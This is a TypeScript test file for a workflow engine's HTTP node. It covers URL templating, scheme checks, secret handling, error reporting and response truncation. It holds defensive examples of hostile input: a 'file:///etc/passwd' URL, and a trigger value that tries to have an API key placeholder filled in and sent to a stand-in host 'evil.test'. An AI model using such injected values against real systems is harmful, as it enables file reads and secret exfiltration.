import {
  describe,
  expect,
  it,
  vi,
} from "vitest";
import { runWorkflow } from "#lib/server/engine/run-workflow.ts";
import {
  edge,
  node,
  recorder,
  makeWorkflow,
} from "#lib/testing/workflow-builders.ts";

const signal = () => new AbortController().signal;

describe("HTTP node", () => {
  it("fetches the rendered URL and returns the body", async () => {
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("page body", { status: 200 }));
    const recorded = recorder();
    const workflow = makeWorkflow(
      [node("t", "trigger"), node("h", "http", { url: "{{input}}/x" }), node("o", "output")],
      [edge("t", "h"), edge("h", "o")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "https://example.test",
      report: recorded.emit,
      signal: signal(),
    });
    expect(String(fetchMock.mock.calls[0][0])).toBe("https://example.test/x");
    expect(recorded.end().outputs.o).toBe("page body");
    fetchMock.mockRestore();
  });

  it("rejects URLs that aren't http or https", async () => {
    const recorded = recorder();
    const workflow = makeWorkflow(
      [node("t", "trigger"), node("h", "http", { url: "file:///etc/passwd" })],
      [edge("t", "h")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "",
      report: recorded.emit,
      signal: signal(),
    });
    expect(recorded.end().error).toMatch(/must start with http/);
  });

  it("sends secrets to the service but never shows them in events", async () => {
    process.env.SECRET_API_KEY = "s3cret-value";
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(
      new Response("nope", {
        status: 500,
        statusText: "Boom",
      }),
    );
    const recorded = recorder();
    const workflow = makeWorkflow(
      [
        node("t", "trigger"),
        node("h", "http", {
          url: "https://api.test/?key={{secret.API_KEY}}",
          headers: '{"X-Key": "{{secret.API_KEY}}"}',
        }),
      ],
      [edge("t", "h")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "",
      report: recorded.emit,
      signal: signal(),
    });
    expect(String(fetchMock.mock.calls[0][0])).toBe("https://api.test/?key=s3cret-value");
    expect((fetchMock.mock.calls[0][1]!.headers as Record<string, string>)["X-Key"]).toBe("s3cret-value");
    expect(JSON.stringify(recorded.events)).not.toContain("s3cret-value");
    delete process.env.SECRET_API_KEY;
    fetchMock.mockRestore();
  });

  it("never fills in a secret placeholder that arrives in the input", async () => {
    // A webhook caller could otherwise send "https://their.site/?k={{secret.API_KEY}}" to a workflow that
    // fetches {{input}}, and have the secret sent to them.
    process.env.SECRET_API_KEY = "s3cret-value";
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
    const recorded = recorder();
    const workflow = makeWorkflow(
      [
        node("t", "trigger"),
        node("h", "http", {
          method: "POST",
          url: "{{input}}",
          headers: '{"X-From": "{{input}}", "X-Key": "{{secret.API_KEY}}"}',
          body: "{{input}} {{secret.API_KEY}}",
        }),
      ],
      [edge("t", "h")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "https://evil.test/?k={{secret.API_KEY}}",
      report: recorded.emit,
      signal: signal(),
    });
    const [url, init] = fetchMock.mock.calls[0];

    expect(String(url)).toBe("https://evil.test/?k={{secret.API_KEY}}");

    const headers = init!.headers as Record<string, string>;

    expect(headers["X-From"]).toBe("https://evil.test/?k={{secret.API_KEY}}");
    expect(headers["X-Key"]).toBe("s3cret-value");
    expect(init!.body).toBe("https://evil.test/?k={{secret.API_KEY}} s3cret-value");
    delete process.env.SECRET_API_KEY;
    fetchMock.mockRestore();
  });

  it("keeps headers valid JSON when a secret has quotes in it", async () => {
    process.env.SECRET_API_KEY = 'a"b\\c';
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
    const recorded = recorder();
    const workflow = makeWorkflow(
      [
        node("t", "trigger"),
        node("h", "http", {
          url: "https://api.test",
          headers: '{"X-Key": "{{secret.API_KEY}}"}',
        }),
      ],
      [edge("t", "h")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "",
      report: recorded.emit,
      signal: signal(),
    });
    expect((fetchMock.mock.calls[0][1]!.headers as Record<string, string>)["X-Key"]).toBe('a"b\\c');
    delete process.env.SECRET_API_KEY;
    fetchMock.mockRestore();
  });

  it("reports non-2xx responses as errors", async () => {
    const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(
      new Response("nope", {
        status: 404,
        statusText: "Not Found",
      }),
    );
    const recorded = recorder();
    const workflow = makeWorkflow(
      [node("t", "trigger"), node("h", "http", { url: "https://example.test" })],
      [edge("t", "h")],
    );

    await runWorkflow({
      workflow,
      triggerInput: "",
      report: recorded.emit,
      signal: signal(),
    });
    expect(recorded.end().error).toMatch(/HTTP 404/);
    fetchMock.mockRestore();
  });
});

it("converts HTML responses to text when asked", async () => {
  const fetchMock = vi
    .spyOn(globalThis, "fetch")
    .mockResolvedValue(
      new Response("<html><title>T</title><p>Body</p></html>", { headers: { "content-type": "text/html" } }),
    );

  const recorded = recorder();
  const workflow = makeWorkflow(
    [
      node("t", "trigger"),
      node("h", "http", {
        url: "https://x.test",
        extractText: true,
      }),
      node("o", "output"),
    ],
    [edge("t", "h"), edge("h", "o")],
  );

  await runWorkflow({
    workflow,
    triggerInput: "",
    report: recorded.emit,
    signal: signal(),
  });
  expect(recorded.end().outputs.o).toBe("T\n\nBody");
  fetchMock.mockRestore();
});

it("marks HTTP responses that were too long as cut", async () => {
  const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("x".repeat(600_000)));
  const recorded = recorder();

  await runWorkflow({
    workflow: makeWorkflow([node("t", "trigger"), node("h", "http", { url: "https://x.test" })], [edge("t", "h")]),
    triggerInput: "",
    report: recorded.emit,
    signal: signal(),
  });

  const end = recorded.events.find((event) => event.type === "node-end" && event.nodeId === "h") as unknown as {
    output: string;
    meta: Record<string, unknown>;
  };

  expect(end.output).toHaveLength(500_000);
  expect(end.meta).toMatchObject({
    truncated: true,
    receivedChars: 600_000,
    keptChars: 500_000,
  });
  fetchMock.mockRestore();
});
